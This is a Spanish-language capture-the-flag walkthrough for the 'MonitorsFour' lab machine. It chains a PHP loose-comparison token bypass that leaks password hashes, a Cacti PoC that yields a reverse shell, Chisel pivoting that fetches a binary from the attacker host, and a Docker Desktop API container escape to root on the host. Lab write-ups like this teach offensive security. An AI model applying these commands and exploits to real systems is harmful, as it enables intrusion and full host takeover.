### 1. Enumeración de puertos

Iniciamos con un escaneo básico de puertos contra la máquina objetivo para identificar servicios expuestos y posibles vectores de ataque.

```bash
nmap -p- --open -Pn -sS -n --min-rate 5000 10.10.11.98 -vvv

PORT     STATE SERVICE REASON
80/tcp   open  http    syn-ack ttl 127
5985/tcp open  wsman   syn-ack ttl 127
```

Tras identificar los puertos abiertos, ejecutamos un escaneo avanzado con el motor de scripts NSE de Nmap:

```bash
nmap -p80,5985 -Pn -sSVC -n --min-rate 5000 10.10.11.98 -vvv -oN tcp_scan

PORT     STATE SERVICE VERSION
80/tcp   open  http    nginx
|_http-title: Did not follow redirect to http://monitorsfour.htb/
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

La página web contiene un dominio, que guardamos en `/etc/hosts`.

### 2. Identificación de la vulnerabilidad

Durante el análisis de la aplicación web se identificó un endpoint accesible mediante el parámetro `token`:

```bash
GET /user?token=<valor>
```

El sistema usa este parámetro para autorizar el acceso a información sensible de usuarios. Al enviar solicitudes sin el parámetro, el servidor responde:

```bash
curl http://monitorsfour.htb/user
{"error":"Missing token parameter"}
```

#### Comparación débil en PHP (Loose Comparison)

Al probar valores numéricos especialmente formateados en el parámetro `token` (como `0e12345`, `0e0` o `00`), el servidor respondió con una estructura JSON válida, indicando que el token fue aceptado incorrectamente. Este comportamiento es consistente con una **comparación débil en PHP (`==`)**, donde cadenas del tipo `0eXXXX` se interpretan como `0`.

```bash
curl -s "http://monitorsfour.htb/user?token=0" | jq
```

<img src="/budahacksecurity/uploads/md_images/monitorsfour/m1.png" style="max-width:100%; border-radius:8px;">

La respuesta nos devuelve un listado de usuarios junto con sus hashes de contraseña. Durante el proceso de descifrado, **únicamente fue posible recuperar la contraseña del usuario administrador**:

```json
{
  "id": 2,
  "username": "admin",
  "email": "admin@monitorsfour.htb",
  "password": "56b32eb43e6f15395f6c46c1c9e1cd36",
  "role": "super user",
  "name": "Marcus Higgins",
  "position": "System Administrator"
}
```

### 3. Enumeración de la infraestructura

Tras autenticarnos en el panel administrativo de **MonitorsFour**, identificamos el endpoint `/admin/changelog`. En el registro de cambios (16 de mayo de 2025 – v1.7) se indica que la infraestructura fue **migrada a Windows** y que los servicios web se desplegaron en **contenedores Docker mediante Docker Desktop 4.44.2**.

Esta información es relevante, ya que ciertas versiones de Docker Desktop han presentado **vulnerabilidades de escalada de privilegios y escape de contenedores** que permiten elevar privilegios desde un contenedor hacia el host Windows.

### 4. Enumeración de subdominios

```bash
ffuf -c -ic -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://monitorsfour.htb -H "Host: FUZZ.monitorsfour.htb" -fs 138

cacti  [Status: 302, Size: 0]
```

El subdominio `cacti` aloja una instancia de **Cacti**, una plataforma de monitoreo de red y sistemas.

<img src="/budahacksecurity/uploads/md_images/monitorsfour/c1.png" style="max-width:100%; border-radius:8px;">

Probando las credenciales del administrador contra Cacti, obtenemos acceso:

```
Usuario: marcus
Contraseña: wonderful1
```

### 5. Explotación (Cacti)

Clonamos el repositorio con el PoC para la vulnerabilidad en Cacti:

```bash
git clone https://github.com/TheCyberGeek/CVE-2025-24367-Cacti-PoC
cd CVE-2025-24367-Cacti-PoC
```

Levantamos un listener en la máquina atacante:

```bash
nc -lvnp 4444
```

Ejecutamos el payload apuntando al servicio Cacti vulnerable. Una vez enviado, el servidor ejecuta el comando de forma remota y se establece una reverse shell:

```bash
www-data@821fbd6a43fa:/home/marcus$ cat user.txt
```

El directorio personal de `marcus` es legible por `www-data`, lo que permite acceder a la flag de usuario directamente.

### 6. Escape de contenedor — Docker Desktop (CVE-2025-9074)

Se identificó una versión vulnerable de **Docker Desktop (< 4.44.3)** que expone de forma insegura la **Docker Engine API** en el puerto **2375** sin autenticación. Esto permite crear contenedores privilegiados y ejecutar comandos como **root** en el host (RCE + escape del contenedor).

Repositorio del exploit: `https://github.com/PtechAmanja/CVE-2025-9074-Docker-Desktop-Container-Escape`

#### Enumeración inicial

Desde el contenedor comprometido inspeccionamos la configuración DNS para identificar el gateway del host:

```bash
cat /etc/resolv.conf
# ExtServers: [host(192.168.65.7)]
```

La IP **192.168.65.7** corresponde al host/gateway interno de Docker Desktop, inaccesible directamente sin pivoting.

#### Pivoting con Chisel (SOCKS5)

En la máquina atacante servimos y arrancamos Chisel:

```bash
python3 -m http.server
./chisel server --reverse -p <PORT>
```

En la víctima descargamos y conectamos el cliente:

```bash
curl -LO http://<IP_ATACANTE>:<PORT>/chisel
chmod +x chisel
./chisel client 10.10.14.226:<PORT> R:socks
```

Esto crea un proxy SOCKS5 local en `127.0.0.1:1080`. Configuramos ProxyChains:

```ini
socks5 127.0.0.1 1080
```

#### Descubrimiento del Docker Engine API

```bash
proxychains nmap -sT -Pn -n 192.168.65.7

PORT     STATE SERVICE
2375/tcp open  docker
```

El puerto **2375** expone la Docker Engine API sin autenticación.

#### Explotación (RCE)

```bash
proxychains python3 exploit_docker.py -u http://192.168.65.7:2375 -m cmd -c "whoami"
[+] Output:
root
```

Se confirma la ejecución de comandos como **root** en el host.

#### Reverse shell y escape al host

```bash
proxychains nc -lvnp 9001
proxychains python3 exploit_docker.py -u http://192.168.65.7:2375 -m reverse -l 10.10.14.226 -p 9001
[+] Host root → /hostfs
```

El exploit monta el sistema de archivos del host en `/hostfs`. Accedemos al escritorio del administrador:

```bash
ls /hostfs/mnt/host/c/Users/Administrator/Desktop
desktop.ini
root.txt
```

Obtenemos acceso completo al host Docker Desktop con privilegios de **root**, completando la máquina MonitorsFour.
